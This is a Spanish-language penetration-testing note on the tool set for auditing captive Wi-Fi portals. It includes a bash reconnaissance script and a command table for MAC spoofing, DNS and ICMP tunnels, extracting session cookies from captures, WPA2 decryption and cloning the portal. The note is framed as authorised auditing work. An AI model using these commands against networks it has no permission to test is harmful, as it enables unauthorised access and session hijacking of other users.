---
tags:
  - Wi-Fi/Portales-Cautivos
  - Tipo/Arsenal
Descripción: "El set mínimo para auditar un portal, el guion de reconocimiento en un solo bloque y por qué aquí casi todo se hace con herramientas del sistema"
Fecha de actualización: 2026-12-16
Nota previa: "[[07 - Detección y evasión en redes con portal]]"
Nota siguiente: "[[09 - Playbook del bypass de portales cautivos]]"
Area: "[[Portales cautivos.base|Portales cautivos]]"
---

<mark style="background: #ADCCFFA6;">El bypass de portales es la única disciplina de este área donde casi no hacen falta herramientas especializadas</mark>: `ip`, `dig`, `curl`, `nmap` y `tshark` cubren el 80 %, y lo específico son dos binarios de túnel. No hay un framework que lo automatice porque cada portal es distinto, y eso es una ventaja: el procedimiento se guioniza y se audita.

# El set

| Herramienta | Estado | Para qué |
| ----------- | ------ | -------- |
| `iproute2` (`ip`) | Base del sistema | Cambiar MAC, IP y rutas |
| `macchanger` | Base de Kali | Lo mismo, con OUI plausible |
| `dhclient` / `dhcpcd` | Base | Pedir IP, con `hostname` y `client-id` propios |
| `dig` / `drill` | Base | Mapear qué resuelve el portal |
| `curl` | Base | Detectar la redirección y manipular parámetros |
| `nmap` | Base | Barrido de egress contra un host propio |
| `arp-scan` | Base | Inventario de clientes autorizados |
| `tshark` | Base | Cookies, SNI, tráfico en claro |
| **`iodine`** | **push 2026-12-11**, 8,1k ★ | Túnel DNS: el único activo |
| **`ptunnel-ng`** | push 2024-11-27, 645 ★ | Túnel ICMP mantenido |
| `bettercap` | Activo | ARP poisoning y escucha |
| `airdecap-ng` | Activo | Descifrar WPA2 con PSK conocida |
| `EAPHammer` | Activo | Clonar el portal y servirlo |
| `dnscat2` | push 2024-03-14, 4,0k ★ | C2 por DNS; **no** es túnel IP |
| `icmptunnel` | push **2022-04-12** | Abandonado; usar `ptunnel-ng` |

# El guion de reconocimiento

Todo lo de [[01 - Reconocimiento del jardín vallado]] en un bloque reutilizable:

```bash
#!/usr/bin/env bash
# Reconocimiento de un portal cautivo. Requiere: un VPS propio y un dominio.
set -u
IFACE="${1:?uso: $0 <interfaz> <mi-vps> <mi-dominio>}"
VPS="${2:?}"; DOM="${3:?}"

echo "== Red =="
ip -br addr show dev "$IFACE"
ip route | grep default
GW=$(ip route | awk '/default/{print $3; exit}')

echo "== Clientes visibles =="
sudo arp-scan --localnet -I "$IFACE" 2>/dev/null | grep -E '^[0-9]'

echo "== DNS =="
printf "  resolvedor asignado -> "; dig +short +time=3 google.com @"$GW" | head -1
printf "  resolvedor externo  -> "; dig +short +time=3 google.com @1.1.1.1 | head -1
printf "  dominio propio      -> "; dig +short +time=3 "p$(date +%s).$DOM" @1.1.1.1 | head -1

echo "== ICMP =="
ping -c 2 -s 1400 -W 3 "$VPS" >/dev/null 2>&1 && echo "  ICMP 1400B: PASA" || echo "  ICMP 1400B: bloqueado"

echo "== IPv6 =="
ping6 -c 2 -W 3 2606:4700:4700::1111 >/dev/null 2>&1 && echo "  IPv6: PASA (bypass completo)" || echo "  IPv6: sin salida"

echo "== Egress TCP =="
nmap -Pn -sT -p 22,53,80,123,443,1194,8080,8443 --open -oG - "$VPS" 2>/dev/null | grep -oE '[0-9]+/open'

echo "== Portal =="
curl -s -o /dev/null -w "  neverssl -> %{http_code} %{redirect_url}\n" --max-time 8 http://neverssl.com/
```

<mark style="background: #FFB86CA6;">Ese guion produce, en menos de un minuto, la tabla de decisiones completa</mark>: qué familia de ataque es viable y en qué orden probarlas. Hay que lanzarlo **antes** de tocar nada, y guardar su salida como primera evidencia del informe.

El procedimiento que ordena todo esto —las señales de cada salida, el control de alcance y el criterio de abandono— es [[09 - Playbook del bypass de portales cautivos]].

# Por tarea

| Tarea | Comando |
| ----- | ------- |
| Cambiar MAC | `sudo ip link set wlan0 down && sudo macchanger -m <mac> wlan0 && sudo ip link set wlan0 up` |
| Generar MAC aleatoria plausible | Bit local a 1, multidifusión a 0 → [[02 - Suplantación de MAC de un cliente autorizado]] |
| Buscar clientes que se fueron | Dos `arp-scan` separados y `comm -23` |
| Pedir IP con identidad propia | `sudo dhclient -v -H "iPhone-de-Ana" wlan0` |
| Ver si el portal intercepta | `curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" http://neverssl.com/` |
| Levantar túnel DNS | `./iodined -f -c -P pass 192.168.99.1 t1.dom` / `./iodine -f -r -P pass t1.dom` |
| Levantar túnel ICMP | `sudo ptunnel-ng -p<vps> -l2222 -r10.0.0.1 -R22` |
| Descifrar WPA2 con PSK pública | `airdecap-ng -e "SSID" -p "clave" captura.cap` |
| Cookies del portal en claro | `tshark -r cap.pcapng -Y 'http.cookie' -T fields -e ip.src -e http.cookie` |
| Clonar el portal | `eaphammer --create-template --url http://portal --name x` |
| Proxy sobre el túnel | `ssh -D 1080 usuario@10.0.0.1` sobre la interfaz `dns0` |

La última fila es la que convierte un túnel en algo usable: una vez `iodine` levanta la interfaz, se abre un SSH por encima y se usa su SOCKS. <mark style="background: #8000E1A6;">Sin ese paso el túnel es una interfaz sin nada que la use</mark>.

# Lo que no existe

1. **No hay escáner de jardín vallado.** Ninguna herramienta enumera automáticamente qué destinos permite un portal antes de autenticar. El guion de arriba es el sustituto, y es manual.
2. **No hay fuzzer de parámetros UAM.** Los parámetros `uamip`, `mac` y `challenge` de la redirección son un objetivo evidente y hay que probarlos a mano con `curl` o Burp → [[05 - Ataques directos a la aplicación del portal]].
3. **No hay detector de "la sesión se identifica sólo por MAC".** Es la comprobación más importante del área y se hace cambiando la MAC y mirando a ver.
4. **No hay nada que pruebe IPv6 de forma sistemática.** <mark style="background: #FF5582A6;">Siendo el bypass más grave y el más fácil de verificar, no hay utilidad que lo compruebe</mark>; son tres comandos que casi nadie ejecuta.

El hueco 2 es el que más valor tendría cerrar: un script que tome la URL de redirección del portal y barra sus parámetros sustituyendo la MAC, el `uamip` y el `challenge` cubriría una clase entera de fallos que hoy se encuentran por casualidad.

# Hardware

| Pieza | Para qué |
| ----- | -------- |
| Cualquier adaptador con MAC cambiable | Es todo lo que hace falta para el bypass |
| Un **VPS con IP pública** | Imprescindible para el barrido de egress y los túneles |
| Un **dominio propio** con subdominio delegable | Imprescindible para el túnel DNS |
| Adaptador en modo monitor | Sólo para la escucha de [[03 - Secuestro de la sesión de un cliente]] |

<mark style="background: #FFB8EBA6;">El VPS y el dominio son el requisito real de este área</mark>, no la tarjeta Wi-Fi: sin un servidor autoritativo propio no hay forma de probar el canal DNS, que es la comprobación más valiosa del conjunto. Conviene tenerlos montados y el subdominio delegado **antes** del engagement, no durante.

> [!info]+ Fuentes de esta nota
> Fechas de último *push* y estrellas de `iodine`, `dnscat2`, `ptunnel-ng` e `icmptunnel`, consultadas en la API de GitHub el 2026-12-16. Comandos de `iodine` e `iodined` del [README del proyecto](https://github.com/yarrick/iodine). Opciones de `dhclient` (`-H`, `-I`), `macchanger` (`-m`), `nmap` (`-Pn -sT --open -oG`), `arp-scan` (`--localnet`) y `airdecap-ng` (`-e`, `-p`), verificadas contra sus respectivas páginas de manual y documentación. `neverssl.com` es un servicio público mantenido para comprobar interceptación HTTP.
